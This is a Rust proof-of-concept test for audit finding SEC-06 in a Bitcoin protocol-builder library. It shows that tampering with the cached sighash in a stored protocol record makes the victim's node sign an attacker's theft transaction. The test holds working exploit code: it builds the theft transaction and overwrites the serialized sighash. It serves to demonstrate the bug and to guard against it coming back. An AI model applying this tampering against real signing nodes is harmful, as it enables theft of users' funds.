//! SEC-06: the stored Protocol is trusted on load (SEC-07) and `sign()` signs the cached
//! `hashed_messages` without recomputing them (SEC-01). Whoever can WRITE the stored
//! protocol record between build() and sign() chooses what the victim's keys sign.
//!
//! The attacker replaces the cached sighash of the victim's ECDSA input with the
//! BIP143 sighash of a theft tx spending the same UTXO to the attacker. The victim's
//! node runs sign(), and the stored signature is a valid authorization of the theft tx.
//!
//! Precondition: write access (and later read access) to the node's protocol storage,
//! without needing the KeyManager keystore.
//!
//! FAILS while the finding reproduces.

use std::str::FromStr;

use bitcoin::{
    absolute::LockTime,
    secp256k1::{Message, PublicKey as SecpPublicKey, Secp256k1, SecretKey},
    sighash::SighashCache,
    transaction::Version,
    Amount, EcdsaSighashType, OutPoint, PublicKey, ScriptBuf, Sequence, Transaction, TxIn, TxOut,
    Txid, Witness,
};
use key_manager::key_type::BitcoinKeyType;
use protocol_builder::{
    builder::{Protocol, ProtocolBuilder},
    tests::utils::TestContext,
    types::{
        connection::{InputSpec, OutputSpec},
        input::{SighashType, SpendMode},
        output::OutputType,
    },
};

#[test]
fn poc_sec_06_tampered_cached_sighash_signed_blindly() {
    let tc = TestContext::new("poc_sec_06").unwrap();
    let km = tc.key_manager();
    let victim = km.derive_keypair(BitcoinKeyType::P2wpkh, 0).unwrap();
    let secp = Secp256k1::new();
    let attacker = PublicKey::new(SecpPublicKey::from_secret_key(
        &secp,
        &SecretKey::from_slice(&[9u8; 32]).unwrap(),
    ));
    let ext = Txid::from_str(&"44".repeat(32)).unwrap();
    let amount = 100_000u64;

    // Victim's legitimate protocol: ext:0 (victim key) -> tx -> 90_000 back to victim.
    let mut p = Protocol::new("sec_06");
    p.add_connection(
        "fund",
        "ext",
        OutputSpec::Auto(OutputType::segwit_key(amount, &victim).unwrap()),
        "tx",
        InputSpec::Auto(SighashType::ecdsa_all(), SpendMode::Segwit),
        None,
        Some(ext),
    )
    .unwrap();
    ProtocolBuilder {}.add_p2wpkh_output(&mut p, "tx", 90_000, &victim).unwrap();
    p.build(km, "sec_06").unwrap();

    // Attacker's theft tx spending the same UTXO.
    let victim_spk = ScriptBuf::new_p2wpkh(&victim.wpubkey_hash().unwrap());
    let theft = Transaction {
        version: Version::TWO,
        lock_time: LockTime::ZERO,
        input: vec![TxIn {
            previous_output: OutPoint { txid: ext, vout: 0 },
            script_sig: ScriptBuf::new(),
            sequence: Sequence::ENABLE_RBF_NO_LOCKTIME,
            witness: Witness::new(),
        }],
        output: vec![TxOut {
            value: Amount::from_sat(99_000),
            script_pubkey: ScriptBuf::new_p2wpkh(&attacker.wpubkey_hash().unwrap()),
        }],
    };
    let theft_sighash = SighashCache::new(&theft)
        .p2wpkh_signature_hash(0, &victim_spk, Amount::from_sat(amount), EcdsaSighashType::All)
        .unwrap();

    // Storage tamper: overwrite tx.inputs[0].hashed_messages[0] in the serialized record.
    let mut v = serde_yaml::to_value(&p).unwrap();
    let nodes = v["graph"]["graph"]["nodes"].as_sequence_mut().expect("petgraph nodes");
    let node = nodes
        .iter_mut()
        .find(|n| n["name"].as_str() == Some("tx"))
        .expect("tx node");
    node["inputs"][0]["hashed_messages"][0] = serde_yaml::Value::Sequence(
        AsRef::<[u8]>::as_ref(&theft_sighash)
            .iter()
            .map(|b| serde_yaml::Value::Number((*b as u64).into()))
            .collect(),
    );
    let mut tampered: Protocol = serde_yaml::from_value(v).expect("record accepted on load");

    // Victim's node continues its normal flow.
    tampered.sign(km, "sec_06").unwrap();
    let sig = tampered.input_ecdsa_signature("tx", 0).unwrap().unwrap();
    let valid_for_theft = Secp256k1::verification_only()
        .verify_ecdsa(&Message::from(theft_sighash), &sig.signature, &victim.inner)
        .is_ok();
    println!(
        "victim signature over attacker theft tx {} (99_000 sat to attacker): valid = {}",
        theft.compute_txid(),
        valid_for_theft
    );
    assert!(!valid_for_theft, "sign() produced a valid signature over an attacker-chosen sighash");
}
